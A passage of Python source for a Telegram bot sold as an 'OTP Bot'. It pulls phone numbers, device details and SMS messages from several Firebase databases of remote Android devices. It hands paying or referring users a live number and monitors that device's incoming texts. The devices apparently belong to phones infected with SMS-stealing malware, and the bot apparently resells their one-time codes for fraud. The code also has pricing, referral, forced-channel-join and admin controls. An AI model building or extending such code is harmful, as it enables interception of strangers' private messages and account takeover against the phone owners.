        clients, _ = prefetched or await _try_fetch_clients(session, fb_url)
        if not clients:
            return 0, 0
        for cid, info in clients.items():
            try:
                if not isinstance(info, dict):
                    continue
                if _is_online(info):
                    online += 1
                else:
                    offline += 1
            except Exception:
                continue
        return online, offline
    finally:
        try:
            await session.close()
        except Exception:
            pass


async def fetch_counts_all_firebases(fb_list: List[tuple], prefetched=None):
    prefetched = prefetched or {}
    tasks = [fetch_counts_from_one(url, tag, prefetched=prefetched.get(url))
             for url, tag in fb_list]
    results = await asyncio.gather(*tasks, return_exceptions=True)
    total_online = 0
    total_offline = 0
    per_fb: Dict[str, dict] = {}
    for (url, tag), r in zip(fb_list, results):
        if isinstance(r, Exception) or not r:
            per_fb[tag] = {"online": 0, "offline": 0}
            continue
        per_fb[tag] = {"online": r[0], "offline": r[1]}
        total_online += r[0]
        total_offline += r[1]
    return total_online, total_offline, per_fb


async def fetch_devices_all_firebases(fb_list: List[tuple],
                                       only_online: bool = True,
                                       max_per_fb: int = 100,
                                       prefetched=None) -> Dict[str, dict]:
    prefetched = prefetched or {}
    tasks = [fetch_devices_from_one(url, tag, only_online,
                                     prefetched=prefetched.get(url))
             for url, tag in fb_list]
    results = await asyncio.gather(*tasks, return_exceptions=True)
    merged = {}
    seen_phones = set()
    seen_cids = set()
    for r in results:
        if isinstance(r, Exception) or not r:
            continue
        for k, v in list(r.items())[:max_per_fb]:
            phone = str(v.get("phone") or "").strip()
            real_cid = str(v.get("real_cid") or "").strip()
            if not _VALID_PHONE_RE.fullmatch(phone):
                continue
            if phone in seen_phones or real_cid in seen_cids:
                continue
            seen_phones.add(phone)
            seen_cids.add(real_cid)
            merged[k] = v
    return merged


async def refresh_global_device_cache():
    global global_device_cache, _last_refresh_time
    if not global_fb_list:
        global_device_cache = {
            "devices": {}, "online_count": 0, "offline_count": 0,
            "per_fb": {},
            "updated_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        }
        _save_global_device_cache(global_device_cache)
        _last_refresh_time = time.monotonic()
        return global_device_cache
    try:
        devices_task = fetch_devices_all_firebases(
            global_fb_list, only_online=True, max_per_fb=150)
        counts_task = fetch_counts_all_firebases(global_fb_list)
        devices, (online_count, offline_count, per_fb) = await asyncio.gather(
            devices_task, counts_task)
        global_device_cache = {
            "devices": devices or {},
            "online_count": online_count,
            "raw_online_count": online_count,
            "offline_count": offline_count,
            "per_fb": per_fb or {},
            "updated_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        }
        _save_global_device_cache(global_device_cache)
        _last_refresh_time = time.monotonic()
    except Exception as exc:
        logger.error("global device cache refresh failed: %s", exc)
    return global_device_cache


async def _global_device_refresh_loop():
    while True:
        try:
            await refresh_global_device_cache()
            await asyncio.sleep(ADMIN_DEVICE_REFRESH_INTERVAL)
        except asyncio.CancelledError:
            raise
        except Exception as exc:
            logger.error("global device refresh loop: %s", exc)
            await asyncio.sleep(ADMIN_DEVICE_REFRESH_INTERVAL)


async def fetch_last_sms(fb_url: str, device_id: str, limit: int = FB_MESSAGES_LIMIT):
    session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
    try:
        url = build_fb_endpoint(fb_url, f"messages/{device_id}",
                                query=f'orderBy="$key"&limitToLast={limit}')
        data, status, _ = await fb_get_json(session, url)
        if status == "SUCCESS" and isinstance(data, (dict, list)):
            return _newest_with_keys(data, limit=limit)
        url = build_fb_endpoint(fb_url, f"messages/{device_id}")
        data, status, _ = await fb_get_json(session, url)
        if status != "SUCCESS" or not isinstance(data, (dict, list)):
            return []
        return _newest_with_keys(data, limit=limit)
    finally:
        try:
            await session.close()
        except Exception:
            pass


# ============================================================
# SESSION & FORCE JOIN
# ============================================================
user_sessions: Dict[int, dict] = {}
sms_monitor_tasks: Dict[int, asyncio.Task] = {}
sms_monitor_state: Dict[int, dict] = {}
admin_panel_live_tasks: Dict[int, asyncio.Task] = {}
bot_instance: Optional[Bot] = None


def _is_member_status(status: str) -> bool:
    return status in {"member", "administrator", "creator"}


async def get_unjoined_channels(bot, user_id: int) -> List[dict]:
    unjoined = []
    if user_id in ADMIN_IDS:
        return unjoined
    for channel in REQUIRED_CHANNELS:
        try:
            member = await bot.get_chat_member(chat_id=channel["id"], user_id=user_id)
            if not _is_member_status(member.status):
                unjoined.append(channel)
        except Exception:
            unjoined.append(channel)
    return unjoined


async def check_force_join(bot, user_id: int) -> bool:
    if user_id in ADMIN_IDS:
        return True
    if not REQUIRED_CHANNELS:
        return True
    for channel in REQUIRED_CHANNELS:
        try:
            member = await bot.get_chat_member(chat_id=channel["id"], user_id=user_id)
            if not _is_member_status(member.status):
                return False
        except Exception:
            return False
    return True


def build_dynamic_force_join_keyboard(unjoined_channels: List[dict]) -> InlineKeyboardMarkup:
    rows: List[List[InlineKeyboardButton]] = []
    for c in unjoined_channels:
        rows.append([InlineKeyboardButton(
            f"🔗 𝗝𝗢𝗜𝗡 {c.get('label', 'CHANNEL')[:25]}",
            url=c["url"])])
    rows.append([InlineKeyboardButton(
        "✅ 𝗖𝗛𝗘𝗖𝗞 𝗠𝗘𝗠𝗕𝗘𝗥𝗦𝗛𝗜𝗣", callback_data="force_verify")])
    return InlineKeyboardMarkup(rows)


def build_forcejoin_caption(first_name: str = "User") -> str:
    return (
        "🔗 𝗖𝗛𝗔𝗡𝗡𝗘𝗟 𝗝𝗢𝗜𝗡 𝗥𝗘𝗤𝗨𝗜𝗥𝗘𝗗\n\n"
        f"👋 Hi {first_name}!\n\n"
        "Join all channels below, then tap\n"
        "✅ 𝗖𝗛𝗘𝗖𝗞 𝗠𝗘𝗠𝗕𝗘𝗥𝗦𝗛𝗜𝗣"
    )


def build_welcome_caption_joined(first_name: str, user_id: int,
                                  remaining: str = "Expired") -> str:
    safe_name = (first_name or "User").strip()
    refer_link = f"https://t.me/{BOT_USERNAME}?start=ref_{user_id}"
    return (
        f"🌸 𝗛𝗶𝗶 {safe_name} ⚡\n\n"
        "🚀 𝗪𝗲𝗹𝗰𝗼𝗺𝗲 𝘁𝗼 𝗢𝗧𝗣 𝗕𝗼𝘁 ✴️\n\n"
        "╭━━━━━━━━━━━━━━━━━━━━━━╮\n"
        f"⌛ 𝗔𝗖𝗖𝗘𝗦𝗦 : {remaining}\n"
        "╰━━━━━━━━━━━━━━━━━━━━━━╯\n\n"
        "🔗 𝗬𝗢𝗨𝗥 𝗥𝗘𝗙𝗘𝗥𝗥𝗔𝗟 𝗟𝗜𝗡𝗞 :\n"
        f"{refer_link}\n\n"
        "🎁 𝟭 𝗥𝗘𝗙𝗘𝗥 = 𝟭 𝗛𝗢𝗨𝗥 𝗔𝗖𝗖𝗘𝗦𝗦\n\n"
        "👇 𝗧𝗮𝗽 𝗯𝗲𝗹𝗼𝘄 𝘁𝗼 𝘀𝘁𝗮𝗿𝘁"
    )


def _new_math_captcha():
    a = random.randint(2, 20)
    b = random.randint(2, 20)
    op = random.choice(("+", "-", "×"))
    answer = a + b if op == "+" else a - b if op == "-" else a * b
    return f"{a} {op} {b}", answer


def _bold_blockquote(text: str) -> str:
    if str(text).lstrip().startswith("<blockquote>"):
        return str(text)
    raw = str(text)

    def convert_plain(value: str) -> str:
        converted = []
        for char in value.replace("*", ""):
            code = ord(char)
            if "A" <= char <= "Z":
                converted.append(chr(0x1D5D4 + (code - ord("A"))))
            elif "a" <= char <= "z":
                converted.append(chr(0x1D5EE + (code - ord("a"))))
            elif "0" <= char <= "9":
                converted.append(chr(0x1D7EC + (code - ord("0"))))
            else:
                converted.append(char)
        return html_escape("".join(converted), quote=False)

    pieces = []
    cursor = 0
    pattern = re.compile(
        r"(?P<html_code><code>(?P<html_inner>.*?)</code>)|(?P<bt>`(?P<bt_inner>[^`]+)`)",
        re.DOTALL | re.IGNORECASE,
    )
    for match in pattern.finditer(raw):
        pieces.append(convert_plain(raw[cursor:match.start()]))
        if match.group("html_code"):
            inner = match.group("html_inner")
            pieces.append(f"<code>{html_escape(inner, quote=False)}</code>")
        else:
            pieces.append(f"<code>{html_escape(match.group('bt_inner'), quote=False)}</code>")
        cursor = match.end()
    pieces.append(convert_plain(raw[cursor:]))
    return f"<blockquote>{''.join(pieces)}</blockquote>"


def styled_button(text: str, callback_data: str, style: str = None):
    kwargs = {"callback_data": callback_data}
    if style:
        kwargs["api_kwargs"] = {"style": style}
    try:
        return InlineKeyboardButton(text, **kwargs)
    except TypeError:
        return InlineKeyboardButton(text, callback_data=callback_data)


# ============================================================
# EXPIRED KB & ACCESS MIDDLEWARE
# ============================================================
def expired_kb():
    return InlineKeyboardMarkup([
        [
            styled_button("🛒 ʙᴜʏ ᴀᴄᴄᴇꜱꜱ", "buy_menu", "success"),
            styled_button("💎 ʀᴇꜰᴇʀʀᴀʟ", "refer_menu", "primary"),
        ],
    ])


async def _require_access(update: Update, context: ContextTypes.DEFAULT_TYPE,
                          *, edit_target=None):
    user = update.effective_user
    uid = user.id

    if maintenance_mode and uid not in ADMIN_IDS:
        text = _bold_blockquote("🛠️ 𝗕𝗢𝗧 𝗠𝗔𝗜𝗡𝗧𝗘𝗡𝗔𝗡𝗖𝗘 𝗠𝗢𝗗𝗘 𝗢𝗡 ⚙️")
        if edit_target is not None and update.callback_query:
            try:
                await update.callback_query.edit_message_text(text, parse_mode="HTML")
            except Exception:
                pass
        elif update.effective_message:
            try:
                await update.effective_message.reply_text(text, parse_mode="HTML")
            except Exception:
                pass
        return False

    try:
        db_user = await db_get_user(uid)
        if db_user and db_user.is_banned:
            if update.effective_message:
                await update.effective_message.reply_text("⛔ 𝗬𝗼𝘂 𝗮𝗿𝗲 𝗯𝗮𝗻𝗻𝗲𝗱.")
            return False
    except Exception as exc:
        logger.warning("ban check failed: %s", exc)

    if REQUIRED_CHANNELS and uid not in ADMIN_IDS:
        joined = await check_force_join(context.bot, uid)
        user_access_state[uid] = joined
        if not joined:
            verified_access_users.discard(uid)
            context.user_data.pop("force_join_captcha", None)
            context.user_data.pop("force_join_verified", None)
            unjoined = await get_unjoined_channels(context.bot, uid)
            kb = build_dynamic_force_join_keyboard(unjoined)
            caption = build_forcejoin_caption(user.first_name or "User")
            if edit_target is not None and update.callback_query:
                try:
                    await update.callback_query.edit_message_text(
                        _bold_blockquote(caption), parse_mode="HTML", reply_markup=kb)
                    return False
                except Exception:
                    pass
            chat_id = (update.effective_chat.id if update.effective_chat
                       else update.callback_query.message.chat_id)
            await context.bot.send_message(
                chat_id=chat_id, text=_bold_blockquote(caption),
                parse_mode="HTML", reply_markup=kb)
            return False

        if (captcha_enabled and uid not in ADMIN_IDS
                and uid not in verified_access_users
                and not context.user_data.get("force_join_verified")):
            question, answer = _new_math_captcha()
            context.user_data["force_join_captcha"] = answer
            captcha_text = _bold_blockquote(
                f"🔐 𝗩𝗘𝗥𝗜𝗙𝗬 𝗖𝗔𝗣𝗧𝗖𝗛𝗔\n\n🧮 Solve: {question} = ?")
            chat_id = (update.effective_chat.id if update.effective_chat
                       else update.callback_query.message.chat_id)
            await context.bot.send_message(
                chat_id=chat_id, text=captcha_text, parse_mode="HTML")
            return False

    if uid not in ADMIN_IDS and not await has_access(uid):
        access_msg = _bold_blockquote(
            "⚠️ 𝗔𝗖𝗖𝗘𝗦𝗦 𝗥𝗘𝗦𝗧𝗥𝗜𝗖𝗧𝗘𝗗\n\n"
            "🔒 𝗬𝗼𝘂𝗿 𝗮𝗰𝗰𝗲𝘀𝘀 𝗵𝗮𝘀 𝗲𝘅𝗽𝗶𝗿𝗲𝗱.\n\n"
            "🎁 𝟭 𝗥𝗘𝗙𝗘𝗥 = 𝟭 𝗛𝗢𝗨𝗥 𝗔𝗖𝗖𝗘𝗦𝗦\n\n"
            "🔗 𝗬𝗢𝗨𝗥 𝗥𝗘𝗙𝗘𝗥𝗥𝗔𝗟 𝗟𝗜𝗡𝗞 :\n"
            f"https://t.me/{BOT_USERNAME}?start=ref_{uid}\n\n"
            "📌 𝗦𝗵𝗮𝗿𝗲 𝘁𝗵𝗶𝘀 𝗹𝗶𝗻𝗸 𝘄𝗶𝘁𝗵 𝗳𝗿𝗶𝗲𝗻𝗱𝘀 𝘁𝗼 𝗴𝗲𝘁 𝗮𝗰𝗰𝗲𝘀𝘀!")
        if edit_target is not None and update.callback_query:
            try:
                await update.callback_query.edit_message_text(
                    access_msg, parse_mode="HTML", reply_markup=expired_kb())
                return False
            except Exception:
                pass
        if update.effective_message:
            try:
                await update.effective_message.reply_text(
                    access_msg, parse_mode="HTML", reply_markup=expired_kb())
            except Exception:
                pass
        return False

    return True


# ============================================================
# MENUS
# ============================================================
def connect_inline_kb(uid: int = 0):
    rows = [
        [
            styled_button("📱 ɢᴇᴛ ɴᴜᴍʙᴇʀ", "generate_number", "success"),
            styled_button("🛒 ʙᴜʏ ᴀᴄᴄᴇꜱꜱ", "buy_menu", "success"),
        ],
        [
            styled_button("💎 ʀᴇꜰᴇʀ & ᴇᴀʀɴ", "refer_menu", "success"),
            styled_button("👤 ᴘʀᴏꜰɪʟᴇ", "profile_menu", "primary"),
        ],
    ]
    if uid in ADMIN_IDS:
        rows.append([styled_button("👑 ᴀᴅᴍɪɴ ᴘᴀɴᴇʟ", "admin_panel_open", "primary")])
    return InlineKeyboardMarkup(rows)


async def _send_main_menu(context, chat_id: int, first_name: str, uid: int):
    remaining = await get_user_remaining_text(uid)
    caption = build_welcome_caption_joined(first_name, uid, remaining)
    await context.bot.send_message(
        chat_id=chat_id,
        text=caption,
        parse_mode="HTML",
        reply_markup=connect_inline_kb(uid),
    )


# ============================================================
# ADMIN KEYBOARDS
# ============================================================
def admin_panel_kb():
    maintenance_label = "🟢 ᴍᴀɪɴᴛᴇɴᴀɴᴄᴇ ᴏꜰꜰ" if maintenance_mode else "🔴 ᴍᴀɪɴᴛᴇɴᴀɴᴄᴇ ᴏɴ"
    captcha_label = "🔐 ᴄᴀᴘᴛᴄʜᴀ ᴏɴ" if captcha_enabled else "🔓 ᴄᴀᴘᴛᴄʜᴀ ᴏꜰꜰ"
    return InlineKeyboardMarkup([
        [
            styled_button("🔥 ꜰɪʀᴇʙᴀꜱᴇ ᴅʙꜱ", "admin_manage_fb", "primary"),
            styled_button("👥 ᴜꜱᴇʀꜱ", "admin_users", "primary"),
        ],
        [
            styled_button("💰 ᴘʀɪᴄɪɴɢ ᴘʟᴀɴꜱ", "admin_plans", "success"),
            styled_button("📢 ʙʀᴏᴀᴅᴄᴀꜱᴛ", "admin_broadcast", "success"),
        ],
        [
            styled_button("💳 ꜱᴇᴛ ᴜᴘɪ", "admin_set_upi", "success"),
            styled_button("📸 ꜱᴇᴛ ǫʀ", "admin_set_qr", "success"),
        ],
        [
            styled_button("📢 ᴏᴛᴘ ɢʀᴏᴜᴘ", "admin_set_otp_group", "primary"),
            styled_button("🔗 ᴄʜᴀɴɴᴇʟꜱ", "admin_channels", "primary"),
        ],
        [
            styled_button(maintenance_label, "admin_toggle_maintenance", "danger"),
            styled_button(captcha_label, "admin_toggle_captcha", "primary"),
        ],
        [
            styled_button("🎁 ɢɪꜰᴛ ᴀᴄᴄᴇꜱꜱ", "admin_gift_access", "success"),
            styled_button("📊 ꜱᴛᴀᴛꜱ", "admin_stats", "primary"),
        ],
        [styled_button("🏠 ᴍᴇɴᴜ", "menu_back", "danger")],
    ])


def admin_users_kb():
    return InlineKeyboardMarkup([
        [styled_button("📊 USER STATS", "admin_user_stats", "primary")],
        [styled_button("🔍 SEARCH USER", "admin_user_search", "primary")],
        [styled_button("🚫 BAN USER", "admin_user_ban", "danger")],
        [styled_button("✅ UNBAN USER", "admin_user_unban", "success")],
        [styled_button("💎 ADD PREMIUM", "admin_user_premium", "success")],
        [styled_button("🗑 REMOVE PREMIUM", "admin_user_revoke", "danger")],
        [styled_button("📢 BROADCAST (DB)", "admin_broadcast_db", "success")],
        [styled_button("🔙 ADMIN PANEL", "admin_panel_open", "danger")],
    ])


def admin_gift_kb():
    return InlineKeyboardMarkup([
        [styled_button("👤 GIFT SINGLE USER", "admin_gift_single", "primary")],
        [styled_button("👥 GIFT ALL USERS", "admin_gift_all", "success")],
        [styled_button("🔙 ADMIN PANEL", "admin_panel_open", "danger")],
    ])


def admin_firebases_kb():
    rows = []
    if not global_fb_list:
        rows.append([styled_button("➕ ADD FIREBASE", "admin_add_firebase", "success")])
    else:
        for i, (url, tag) in enumerate(global_fb_list):
            rows.append([
                styled_button(f"🔥 {tag}", f"admin_fb_info:{i}", "primary"),
                styled_button("🗑 ᴅᴇʟ", f"admin_fb_del_confirm:{i}", "danger"),
            ])
        if len(global_fb_list) < MAX_FIREBASES:
            rows.append([styled_button("➕ ADD FIREBASE", "admin_add_firebase", "success")])
    rows.append([styled_button("🔙 ADMIN PANEL", "admin_panel_open", "danger")])
    return InlineKeyboardMarkup(rows)


def admin_fb_delete_confirm_kb(idx: int):
    return InlineKeyboardMarkup([
        [
            styled_button("✅ ʏᴇꜱ, ᴅᴇʟᴇᴛᴇ", f"admin_fb_del_yes:{idx}", "danger"),
            styled_button("❌ ᴄᴀɴᴄᴇʟ", "admin_manage_fb", "primary"),
        ],
    ])


def admin_back_kb():
    return InlineKeyboardMarkup([
        [styled_button("🔙 ADMIN PANEL", "admin_panel_open", "danger")]])


def admin_channels_kb():
    rows = []
    for index, channel in enumerate(REQUIRED_CHANNELS):
        rows.append([styled_button(
            f"🗑 REMOVE {channel.get('label', channel.get('id', '?'))[:35]}",
            f"admin_remove_channel:{index}", "danger")])
    rows.append([styled_button("➕ ADD CHANNEL", "admin_add_channel", "success")])
    rows.append([styled_button("🔙 ADMIN PANEL", "admin_panel_open", "primary")])
    return InlineKeyboardMarkup(rows)


def admin_plans_kb():
    rows = []
    plans = BOT_SETTINGS.get("plans", DEFAULT_PLANS)
    for key, plan in plans.items():
        rows.append([
            styled_button(f"💎 {plan['label']} — ₹{plan['price']}",
                          f"admin_plan_edit:{key}", "primary"),
            styled_button("🗑 ᴅᴇʟᴇᴛᴇ",
                          f"admin_plan_del_confirm:{key}", "danger"),
        ])
    rows.append([styled_button("➕ ADD NEW PLAN", "admin_plan_add", "success")])
    rows.append([styled_button("🔙 ADMIN PANEL", "admin_panel_open", "danger")])
    return InlineKeyboardMarkup(rows)


def admin_plan_delete_confirm_kb(key: str):
    return InlineKeyboardMarkup([
        [
            styled_button("✅ ʏᴇꜱ, ᴅᴇʟᴇᴛᴇ", f"admin_plan_del_yes:{key}", "danger"),
            styled_button("❌ ᴄᴀɴᴄᴇʟ", "admin_plans", "primary"),
        ],
    ])


# ============================================================
# ADMIN PANEL LIVE
# ============================================================
def _build_admin_fb_text() -> str:
    if not global_fb_list:
        return ("📋 *Manage Firebases*\n\nAbhi koi Firebase add nahi hai.")
    lines = ["📋 *Manage Firebases*\n"]
    per_fb = global_device_cache.get("per_fb", {}) or {}
    for url, tag in global_fb_list:
        counts = per_fb.get(tag) or {}
        online = int(counts.get("online", 0))
        offline = int(counts.get("offline", 0))
        lines.append(f"*{tag}*\n   🟢 {online}  |  🔴 {offline}  |  📊 {online + offline}")
    lines.append(f"\nTotal panels: {len(global_fb_list)}/{MAX_FIREBASES}")
    lines.append(f"Cache: `{global_device_cache.get('updated_at') or 'not loaded'}`")
    return "\n".join(lines)


async def _admin_panel_live_loop(bot, uid: int, chat_id: int, message_id: int):
    last_rendered = ""
    try:
        while True:
            await asyncio.sleep(ADMIN_PANEL_EDIT_INTERVAL)
            if uid not in admin_panel_live_tasks:
                break
            text = _build_admin_fb_text()
            if text == last_rendered:
                continue
            try:
                await bot.edit_message_text(
                    chat_id=chat_id, message_id=message_id, text=text,
                    parse_mode="Markdown", reply_markup=admin_firebases_kb())
                last_rendered = text
            except Exception as exc:
                msg = str(exc).lower()
                if "message is not modified" in msg:
                    last_rendered = text
                    continue
                if "message to edit not found" in msg or "message can't be edited" in msg:
                    break
    except asyncio.CancelledError:
        raise
    except Exception as exc:
        logger.error("admin panel live loop crashed: %s", exc)
    finally:
        admin_panel_live_tasks.pop(uid, None)


def _stop_admin_panel_live_task(uid: int):
    task = admin_panel_live_tasks.pop(uid, None)
    if task and not task.done():
        task.cancel()


async def _start_admin_panel_live_task(bot, uid: int, chat_id: int, message_id: int):
    _stop_admin_panel_live_task(uid)
    task = asyncio.create_task(_admin_panel_live_loop(bot, uid, chat_id, message_id))
    admin_panel_live_tasks[uid] = task


# ============================================================
# SESSION & EDIT HELPERS
# ============================================================
async def _ensure_session(uid: int):
    sess = user_sessions.get(uid)
    if not sess:
        sess = {"fb_list": [], "active_fb_idx": 0, "devices": {},
                "current_device": "", "mode": "online",
                "awaiting_fb_add": False, "device_page": 0}
        user_sessions[uid] = sess
    return sess


async def _safe_edit_callback_message(q, text: str, *, parse_mode=None, reply_markup=None):
    msg = q.message
    is_photo = bool(getattr(msg, "photo", None))
    try:
        if is_photo:
            await q.edit_message_caption(
                caption=text, parse_mode=parse_mode, reply_markup=reply_markup)
        else:
            await q.edit_message_text(
                text, parse_mode=parse_mode, reply_markup=reply_markup)
        return True
    except Exception as e1:
        err = str(e1).lower()
        if "message is not modified" in err:
            return True
        try:
            await msg.delete()
        except Exception:
            pass
        try:
            await q.bot.send_message(
                chat_id=msg.chat_id, text=text,
                parse_mode=parse_mode, reply_markup=reply_markup)
            return True
        except Exception as e2:
            logger.error("safe edit failed: %s | fallback: %s", e1, e2)
            return False


# ============================================================
# START
# ============================================================
async def start_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    first_name = update.effective_user.first_name or "User"
    username = update.effective_user.username or str(uid)

    try:
        await db_upsert_user(uid, username=update.effective_user.username,
                             first_name=update.effective_user.first_name)
    except Exception as exc:
        logger.error("DB upsert failed uid=%s: %s", uid, exc)

    context.user_data.pop("force_join_captcha", None)
    context.user_data.pop("force_join_verified", None)

    if update.message and update.message.text and " " in update.message.text:
        parts = update.message.text.split(maxsplit=1)
        if len(parts) > 1 and parts[1].startswith("ref_"):
            try:
                referrer_id = int(parts[1][4:])
                result = await process_referral(referrer_id, uid)
                if result["success"]:
                    try:
                        ref_msg = _bold_blockquote(
                            "🎉 𝗥𝗘𝗙𝗘𝗥𝗥𝗔𝗟 𝗦𝗨𝗖𝗖𝗘𝗦𝗦\n\n"
                            f"👤 @{username} 𝗝𝗢𝗜𝗡𝗘𝗗\n\n"
                            "⏳ +𝟭 𝗛𝗢𝗨𝗥 𝗔𝗖𝗖𝗘𝗦𝗦 𝗔𝗗𝗗𝗘𝗗")
                        await context.bot.send_message(
                            chat_id=referrer_id, text=ref_msg, parse_mode="HTML")
                    except Exception as exc:
                        logger.warning("referral notify failed: %s", exc)
            except (ValueError, TypeError):
                pass

    await _ensure_session(uid)

    if not await _require_access(update, context):
        return

    try:
        if uid not in ADMIN_IDS:
            trial_result = await db_claim_free_trial(uid, NEW_USER_FREE_SECONDS)
            if trial_result["success"]:
                logger.info("[TRIAL] 30 min granted uid=%s", uid)
            else:
                logger.info("[TRIAL] not granted uid=%s reason=%s",
                            uid, trial_result["reason"])
    except Exception as exc:
        logger.error("trial claim failed uid=%s: %s", uid, exc)

    stop_sms_monitor(uid)
    _stop_admin_panel_live_task(uid)
    sess = await _ensure_session(uid)
    sess["devices"] = {}
    sess["current_device"] = ""
    sess["mode"] = "online"
    sess["awaiting_fb_add"] = False
    context.user_data.pop("awaiting_url", None)
    context.user_data.pop("awaiting_fb_add", None)

    await _send_main_menu(context, update.effective_chat.id, first_name, uid)


# ============================================================
# REFERRAL
# ============================================================
async def process_referral(referrer_id: int, referred_id: int) -> dict:
    if referrer_id == referred_id:
        return {"success": False, "reason": "self_referral"}
    if referrer_id in ADMIN_IDS:
        return {"success": False, "reason": "admin_referrer"}
    try:
        ref_user = await db_get_user(referrer_id)
        if not ref_user:
            return {"success": False, "reason": "invalid_referrer"}
        new_user = await db_get_user(referred_id)
        if not new_user:
            await db_upsert_user(referred_id)
            new_user = await db_get_user(referred_id)
        if new_user.referred_by is not None:
            return {"success": False, "reason": "already_referred"}
        async with SessionLocal() as session:
            async with session.begin():
                await session.execute(
                    update(User).where(User.telegram_id == referred_id)
                    .values(referred_by=referrer_id))
                await session.execute(
                    update(User).where(User.telegram_id == referrer_id)
                    .values(referral_count=User.referral_count + 1))
        await db_grant_referral(referrer_id, REFERRAL_SECONDS)
        return {"success": True, "reason": "ok"}
    except Exception as exc:
        logger.error("process_referral error: %s", exc)
        return {"success": False, "reason": "error"}


# ============================================================
# CAPTCHA / FORCE VERIFY
# ============================================================
async def captcha_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if "force_join_captcha" not in context.user_data:
        return
    raw = (update.message.text or "").strip()
    try:
        answer = int(re.sub(r"\D", "", raw))
    except ValueError:
        await update.message.reply_text(
            _bold_blockquote("❌ 𝗪𝗥𝗢𝗡𝗚 𝗔𝗡𝗦𝗪𝗘𝗥\n\n🧮 Sirf number bhejein."),
            parse_mode="HTML")
        return
    if answer != context.user_data.get("force_join_captcha"):
        question, new_answer = _new_math_captcha()
        context.user_data["force_join_captcha"] = new_answer
        await update.message.reply_text(
            _bold_blockquote(f"❌ 𝗪𝗥𝗢𝗡𝗚 𝗔𝗡𝗦𝗪𝗘𝗥\n\n🧮 Try: {question} = ?"),
            parse_mode="HTML")
        return
    context.user_data.pop("force_join_captcha", None)
    context.user_data["force_join_verified"] = True
    verified_access_users.add(update.effective_user.id)
    await update.message.reply_text(
        _bold_blockquote("✅ 𝗖𝗔𝗣𝗧𝗖𝗛𝗔 𝗩𝗘𝗥𝗜𝗙𝗜𝗘𝗗\n\n✅ 𝗔𝗖𝗖𝗘𝗦𝗦 𝗚𝗥𝗔𝗡𝗧𝗘𝗗!"),
        parse_mode="HTML")
    await _send_main_menu(context, update.effective_chat.id,
                          update.effective_user.first_name or "User",
                          update.effective_user.id)


async def force_verify_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    uid = q.from_user.id
    first_name = q.from_user.first_name or "User"

    if maintenance_mode and uid not in ADMIN_IDS:
        try:
            await q.edit_message_text(
                _bold_blockquote("🛠️ 𝗠𝗔𝗜𝗡𝗧𝗘𝗡𝗔𝗡𝗖𝗘 𝗢𝗡"), parse_mode="HTML")
        except Exception:
            pass
        return

    joined = await check_force_join(context.bot, uid)
    user_access_state[uid] = joined

    if joined:
        verified_access_users.discard(uid)
        context.user_data.pop("force_join_captcha", None)
        context.user_data.pop("force_join_verified", None)
        try:
            await q.answer("✅ All channels joined!")
        except Exception:
            pass
        try:
            await q.message.delete()
        except Exception:
            pass
        if captcha_enabled and uid not in ADMIN_IDS:
            question, answer = _new_math_captcha()
            context.user_data["force_join_captcha"] = answer
            await context.bot.send_message(
                chat_id=q.message.chat_id,
                text=_bold_blockquote(
                    f"🔐 𝗩𝗘𝗥𝗜𝗙𝗬 𝗖𝗔𝗣𝗧𝗖𝗛𝗔\n\n🧮 Solve: {question} = ?"),
                parse_mode="HTML")
        else:
            await _send_main_menu(context, q.message.chat_id, first_name, uid)
    else:
        verified_access_users.discard(uid)
        context.user_data.pop("force_join_captcha", None)
        unjoined = await get_unjoined_channels(context.bot, uid)
        try:
            await q.answer("❌ Join all channels first!", show_alert=True)
        except Exception:
            pass
        kb = build_dynamic_force_join_keyboard(unjoined)
        try:
            await q.message.delete()
        except Exception:
            pass
        await context.bot.send_message(
            chat_id=q.message.chat_id,
            text=_bold_blockquote(build_forcejoin_caption(first_name)),
            parse_mode="HTML", reply_markup=kb)


# ============================================================
# GENERATE NUMBER (FIXED: live refresh + valid phone only + no dup)
# ============================================================
async def generate_number_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    if not await _require_access(update, context, edit_target=q.message):
        return
    uid = q.from_user.id
    chat_id = q.message.chat_id
    sess = await _ensure_session(uid)

    if not global_fb_list:
        await _safe_edit_callback_message(
            q, "⚠️ *No numbers available right now.*",
            parse_mode="Markdown", reply_markup=connect_inline_kb(uid))
        return

    await _safe_edit_callback_message(q, "⚡ Generating...")
    devices = dict(global_device_cache.get("devices") or {})
    sess["fb_list"] = list(global_fb_list)

    valid_devices = {
        k: v for k, v in devices.items()
        if _VALID_PHONE_RE.fullmatch(str(v.get("phone") or "").strip())
    }

    if not valid_devices:
        try:
            await refresh_global_device_cache()
            devices = dict(global_device_cache.get("devices") or {})
            valid_devices = {
                k: v for k, v in devices.items()
                if _VALID_PHONE_RE.fullmatch(str(v.get("phone") or "").strip())
            }
        except Exception as exc:
            logger.warning("live refresh failed: %s", exc)

    if not valid_devices:
        await _safe_edit_callback_message(
            q, "⚠️ *No online number ready.*",
            parse_mode="Markdown", reply_markup=connect_inline_kb(uid))
        return

    # Avoid immediately repeating exact same number if multiple available
    prev_dev = sess.get("current_device")
    choice_pool = list(valid_devices.items())
    if len(choice_pool) > 1 and prev_dev:
        filtered = [(k, v) for k, v in choice_pool if k != prev_dev]
        if filtered:
            choice_pool = filtered

    device_id, info = random.choice(choice_pool)
    sess["devices"] = {device_id: info}
    sess["current_device"] = device_id
    sess["mode"] = "online"

    tag = info.get("fb_tag", "?")
    real_cid = info.get("real_cid", device_id)
    phone = info.get("phone") or "—"
    raw = info.get("raw") or {}
    network = _get_raw_attr(raw, ("network", "operator", "carrier", "simOperator"))
    android = _get_raw_attr(raw, ("android", "androidVersion", "os", "sdk", "version"))
    battery = _get_raw_attr(raw, ("battery", "batteryLevel", "battery_level", "bat"))
    if isinstance(battery, (int, float)):
        battery = f"{int(battery)}%"

    stop_sms_monitor(uid)
    baseline_fingerprints = set()
    try:
        baseline_pairs = await fetch_last_sms(
            info.get("fb_url", ""), real_cid, limit=50)
        baseline_fingerprints = {
            _msg_fingerprint(key, message) for key, message in baseline_pairs
        }
    except Exception as exc:
